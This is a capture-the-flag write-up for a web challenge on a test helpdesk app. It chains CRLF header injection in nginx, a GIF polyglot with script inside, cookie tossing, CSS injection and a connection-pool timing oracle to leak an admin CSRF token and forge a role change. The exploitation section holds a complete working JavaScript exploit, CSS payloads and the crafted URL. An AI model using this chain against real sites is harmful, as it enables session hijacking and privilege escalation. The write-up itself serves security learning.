# OLT

## Summary

js on files.tessera.test thanks to a CRLF in the attachment name, then a cookie tossed so the admin pages pull my theme, and my theme is css injection. chrome only gives 6 sockets per host, that's enough to leak the admin csrf bit by bit, and after that the admin makes me agent himself, vault open

you get the full docker-compose. nginx 1.31 in front of two hosts, `helpdesk.tessera.test` for the app and `files.tessera.test` for the attachments, then express, redis and a puppeteer bot

flag lives on /staff/vault and you need admin or agent to see it. agent is a role only the admin hands out, with a POST /staff/members carrying the csrf token of his session

the bot: admin login, then my link (must be on helpdesk or files), 75 s on it. any popup gets closed after 3 s, this 3 s comes back later

## Code analysis

attachments are served by nginx directly, no express in the middle, and at nginx/tessera.conf:29-31 the file name is copied from the url right into a header:

```nginx
location ~ "^/(?<fid>[a-f0-9]{32})/(?<fname>[^/]+)$" {
    alias /srv/files/$fid;
    add_header Content-Disposition 'inline; filename="$fname"' always;
    add_header Content-Security-Policy "default-src 'none'; img-src 'self'; style-src 'unsafe-inline'; sandbox" always;
    add_header X-Content-Type-Options nosniff always;
```

`fname` is captured after nginx decoded the uri, which means a `%0d%0a` lands as a true CRLF inside Content-Disposition. Content-Type, it takes it from the extension at the end of the url. put both together with `a%0d%0a%0d%0a.html`: headers stop in the middle of Content-Disposition, the CSP with its sandbox and the nosniff get pushed into the body, html page and zero CSP

for the file content, sniffImage checks the first bytes and nothing after, so `GIF89a<script>...</script>` is a gif for it. one annoying thing, Content-Length still has the size of the full file and the end of my script got cut, 1200 `B` of padding fixed that

both hosts sit under tessera.test. same site, so a cookie with `Domain=tessera.test` set from files is sent to helpdesk too

on the helpdesk side each page you see logged in pulls `/theme.css`, and this css is generated from the theme of whatever session requests it (server.js:339, views.js:149):

```js
exports.themeCss = t => `.topbar { background-color: ${t.primary} }
.topbar a, .topbar .linkish { color: ${t.onPrimary} }
```

the filter is cleanTheme (server.js:134) and its blacklist is short, `}`, `<` and `\`, that's all. `{` is allowed, so a colour can open a nested rule and the `}` of the template closes it for me, one free rule per key

what is there to read with css? the csrf, it's in a meta on every page (views.js:21), `<meta name="csrf-token" content="...">`, and `:has()` lets a selector on that meta decide how `.topbar` looks

exfil the classic way is dead, helpdesk CSP says `img-src 'self'` so no url to my server. on 'self' i still have `/api/live/poll?timeout=30000`, a long poll that keeps the connection open for up to 30 s

`PUT /api/v1/theme` sits behind `cors()` too (server.js:64, 77), so my API token is enough to rewrite my theme from any origin

## Exploitation

before building anything i wanted to see the header injection on the handout nginx for myself, with a file starting by GIF89a:

```bash
~ ❯ curl -s -i --noproxy '*' -H 'Host: files.tessera.test' "http://127.0.0.1:18081/0123456789abcdef0123456789abcdef/a%0d%0a%0d%0a.html" | head -c 600 | cat -A | head -20
HTTP/1.1 200 OK^M$
Server: nginx/1.31.11^M$
Date: Fri, 11 Dec 2026 16:26:21 GMT^M$
Content-Type: text/html^M$
Content-Length: 831^M$
Last-Modified: Fri, 11 Dec 2026 16:26:14 GMT^M$
Connection: keep-alive^M$
ETag: "6b1c2426-33f"^M$
Content-Disposition: inline; filename="a^M$
^M$
.html"^M$
Content-Security-Policy: default-src 'none'; img-src 'self'; style-src 'unsafe-inline'; sandbox^M$
X-Content-Type-Options: nosniff^M$
Cache-Control: private, max-age=600^M$
Accept-Ranges: bytes^M$
^M$
GIF89aAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

that empty line after `filename="a` is where the browser thinks the headers are over, so chrome gets a text/html page on files.tessera.test and my script runs

first job of this js is to plant my own session cookie, scoped on the theme path of the helpdesk and nothing else:

```js
document.cookie = `tessera_sid=${SID}; Domain=tessera.test; Path=/theme.css`;
```

with two cookies of the same name chrome puts the longest path first, and express-session takes the first `tessera_sid` it reads. the admin opening a helpdesk page still gets his own page, his csrf in the meta, it's just `/theme.css` that comes from my session

i stuff the test on the token in the `primary` colour:

```css
#1f3b57; html:has(meta[name=csrf-token][content^="a0"], meta[name=csrf-token][content^="a1"], ...) & { background-image: url(/api/live/poll?timeout=6000&n=1&k=0), url(/api/live/poll?timeout=6000&n=1&k=1), ... 6 url
```

token matches one of the prefixes -> 6 long polls as topbar background. 6 is exactly the chrome socket limit per host, helpdesk is jammed, and files notices it because its 6 no-cors fetches of `/static/favicon.svg` don't come back in time (they reject anyway, helmet sends `Cross-Origin-Resource-Policy: same-origin`, but a reject is still an answer that came back)

i tried the oracle on the docker bot, once without the cookie and once with, the js writes the count in my theme, 6 when every probe returned and 0 when all of them stayed stuck:

```json
"heading":"x nocookie=6 cookie=0"
```

one popup gives one yes/no on a set of prefixes. hex is 16 chars so a binary search costs 4 popups per char, 128 for the 32. each round the js puts a new theme through the API, opens some light admin page (`/tickets/new`), waits, counts the probes, closes, and again:

```js
(async () => {
  const H = "http://helpdesk.tessera.test";
  const TOKEN = "__TOKEN__";
  const SID = "__SID__";
  const USER = "__USER__";
  const HEX = "0123456789abcdef";
  const Q = new URLSearchParams(location.hash.slice(1));
  const OPEN_WAIT = +(Q.get("ow") || 350);
  const PROBE_WAIT = +(Q.get("pw") || 200);
  const CLOSE_WAIT = +(Q.get("cw") || 120);
  const PAGE = Q.get("pg") || "/tickets/new";
  const S = ms => new Promise(r => setTimeout(r, ms));
  const F = u => fetch(u, { mode: "no-cors", credentials: "include" }).then(() => 1, () => 1);
  const log = [];
  const t0 = performance.now();
  const report = async extra => {
    try {
      await fetch(H + "/api/v1/theme", {
        method: "PUT",
        headers: { "Authorization": "Bearer " + TOKEN, "Content-Type": "application/json" },
        body: JSON.stringify({ heading: "x " + extra }),
      });
    } catch (e) {}
  };
  let nonce = 0;
  const setTheme = async prefixes => {
    nonce++;
    const sel = prefixes.map(p => `meta[name=csrf-token][content^="${p}"]`).join(", ");
    const urls = Array.from({ length: 6 }, (_, k) => `url(/api/live/poll?timeout=6000&n=${nonce}&k=${k})`).join(", ");
    const primary = `#1f3b57; html:has(${sel}) & { background-image: ${urls}`;
    await fetch(H + "/api/v1/theme", {
      method: "PUT",
      headers: { "Authorization": "Bearer " + TOKEN, "Content-Type": "application/json" },
      body: JSON.stringify({ primary }),
    });
  };
  const saturated = async () => {
    const ok = await Promise.all(Array.from({ length: 6 }, () => Promise.race([F(H + "/static/favicon.svg?r=" + Math.random()), S(PROBE_WAIT).then(() => 0)])));
    return ok.reduce((a, b) => a + b, 0) === 0;
  };
  const measure = async prefixes => {
    await setTheme(prefixes);
    const w = window.open(H + PAGE, "m" + nonce);
    await S(OPEN_WAIT);
    const s = await saturated();
    w && w.close();
    await S(CLOSE_WAIT);
    return s;
  };
  try {
    document.cookie = `tessera_sid=${SID}; Domain=tessera.test; Path=/theme.css`;
    let known = "";
    for (let i = 0; i < 32; i++) {
      let cand = HEX.split("");
      while (cand.length > 1) {
        const half = cand.slice(0, cand.length >> 1);
        cand = (await measure(half.map(c => known + c))) ? half : cand.slice(half.length);
      }
      known += cand[0];
      log.push(known.length + ":" + Math.round(performance.now() - t0));
    }
    const body = new URLSearchParams({ username: USER, role: "agent", _csrf: known });
    await fetch(H + "/staff/members", { method: "POST", mode: "no-cors", credentials: "include", body }).catch(() => {});
    document.cookie = `tessera_sid=; Domain=tessera.test; Path=/theme.css; Max-Age=0`;
    await report("csrf=" + known + " ms=" + Math.round(performance.now() - t0));
  } catch (e) {
    await report("err " + e + " " + log.join(","));
  }
})();
```

once the 32 chars are known it fires the POST /staff/members. a urlencoded body in no-cors is a simple request, and files and helpdesk being same site the Lax cookie of the admin goes with it. i can't read the answer because of CORP, i don't care, the role is changed

the timings are read from the url fragment, because two clocks are against me, the popup has to live long enough for the measure but the bot kills it at 3 s, and the whole thing must end before 75 s

## Steps to reproduce

1. make an account, log in, grab the API token in Settings (the theme fields on this page are what the js rewrites)

![register](img/olt/screen1.png)

![settings](img/olt/screen2.png)

you also need a `tessera_sid` of miau. it's httponly, so either devtools or a second login from a terminal, the two sessions live side by side. i went with the terminal

2. fill `__TOKEN__`, `__SID__` and `__USER__`, then `GIF89a<script>...</script>` around the js and 1200 `B` behind, name it shot.gif and attach it as screenshot of a new ticket

![file chooser](img/olt/screen3.png)

![new ticket](img/olt/screen4.png)

3. Escalate comes prefilled with `http://files.tessera.test/<fid>/shot.gif`, i just replace the file name by the CRLF one and stick the timings after:

```text
http://files.tessera.test/672637c3a22b4d2f33f421fd2c0ed8e0/a%0d%0a%0d%0a.html#ow=250&pw=150&cw=70
```

![ticket and escalate](img/olt/screen5.png)

![escalated](img/olt/screen6.png)

4. while the bot reviews you can watch the leak grow in your own theme. /api/v1/me 30 s after escalating (i cut it at 260 chars), already 24 chars of prefix:

```text
{"username":"miau","role":"customer","theme":{"primary":"#1f3b57; html:has(meta[name=csrf-token][content^=\"b0496c65e1191a08f5f8d358\"], meta[name=csrf-token][content^=\"b0496c65e1191a08f5f8d359\"]) & { background-image: url(/api/live/poll?timeout=600
```

20 s more and it's finished, role is agent and the heading colour holds the csrf:

```json
{"username":"miau","role":"agent","theme":{"primary":"#1f3b57","onPrimary":"#ffffff","accent":"#2a7ab0","surface":"#ffffff","border":"#d5dde6","heading":"x csrf=b0496c65e1191a08f5f8d35b94914242 ms=59899"}}
```

Settings shows it too:

![settings after the leak](img/olt/screen7.png)

5. /staff/vault lets me in now:

![vault](img/olt/screen8.png)

```text
Tessera break-glass credential
```
